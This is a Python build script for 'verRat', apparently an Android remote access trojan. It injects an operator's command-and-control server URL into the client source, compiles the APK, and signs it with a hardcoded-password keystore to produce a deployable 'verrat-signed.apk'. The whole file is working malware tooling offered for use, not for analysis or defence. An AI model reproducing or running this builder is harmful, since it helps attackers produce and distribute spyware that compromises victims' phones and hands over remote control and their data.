#!/usr/bin/env python3
"""
builder/build.py
Local APK builder — injects C2 URL, compiles, signs, and outputs verrat.apk.
Requirements: JDK 17, Android SDK (ANDROID_HOME set), keytool in PATH.

Usage:
    python3 build.py --c2 http://1.2.3.4:5000
"""

import argparse
import os
import shutil
import subprocess
import sys
from pathlib import Path

ROOT   = Path(__file__).parent.parent
CLIENT = ROOT / "client"
SOCKET_CLIENT = (
    CLIENT / "app/src/main/java/com/verrat/client/utils/SocketClient.java"
)
OUT_APK = ROOT / "verrat-signed.apk"


def run(cmd: list, cwd=None):
    result = subprocess.run(cmd, cwd=cwd,
                            stdout=subprocess.PIPE,
                            stderr=subprocess.STDOUT,
                            text=True)
    if result.returncode != 0:
        print(result.stdout)
        sys.exit(f"[!] Command failed: {' '.join(cmd)}")
    return result.stdout


def inject_c2(url: str):
    text = SOCKET_CLIENT.read_text()
    if url not in text:
        text = text.replace("http://YOUR_C2_IP:5000", url)
        SOCKET_CLIENT.write_text(text)
        print(f"[+] C2 URL set: {url}")
    else:
        print(f"[~] C2 URL already set: {url}")


def build_apk():
    gradle = str(CLIENT / "gradlew")
    os.chmod(gradle, 0o755)
    print("[+] Compiling APK (this takes a minute)...")
    run([gradle, "assembleRelease"], cwd=str(CLIENT))
    unsigned = CLIENT / "app/build/outputs/apk/release/app-release-unsigned.apk"
    if not unsigned.exists():
        sys.exit("[!] APK not found after build.")
    return unsigned


def sign_apk(unsigned: Path) -> Path:
    ks = ROOT / "builder" / "verrat.keystore"
    if not ks.exists():
        print("[+] Generating debug keystore...")
        run([
            "keytool", "-genkeypair", "-v",
            "-keystore", str(ks),
            "-alias",    "verrat",
            "-keyalg",   "RSA",
            "-keysize",  "2048",
            "-validity", "10000",
            "-storepass", "verrat123",
            "-keypass",   "verrat123",
            "-dname",     "CN=verRat, OU=Dev, O=Dev, L=US, S=US, C=US"
        ])

    android_home = os.environ.get("ANDROID_HOME", "")
    if not android_home:
        sys.exit("[!] ANDROID_HOME is not set.")

    build_tools_dir = Path(android_home) / "build-tools"
    versions = sorted(build_tools_dir.iterdir(), reverse=True)
    if not versions:
        sys.exit("[!] No build-tools found in Android SDK.")
    apksigner = versions[0] / "apksigner"

    signed = ROOT / "verrat-signed.apk"
    print("[+] Signing APK...")
    run([
        str(apksigner), "sign",
        "--ks",          str(ks),
        "--ks-key-alias", "verrat",
        "--ks-pass",     "pass:verrat123",
        "--key-pass",    "pass:verrat123",
        "--out",         str(signed),
        str(unsigned)
    ])
    return signed


def main():
    parser = argparse.ArgumentParser(description="verRat APK builder")
    parser.add_argument("--c2", required=True,
                        help="C2 server URL (e.g. http://1.2.3.4:5000)")
    args = parser.parse_args()

    inject_c2(args.c2)
    unsigned = build_apk()
    signed   = sign_apk(unsigned)
    print(f"\n[OK] APK ready: {signed}")
    size_mb = signed.stat().st_size / (1024 * 1024)
    print(f"     Size: {size_mb:.2f} MB")


if __name__ == "__main__":
    main()
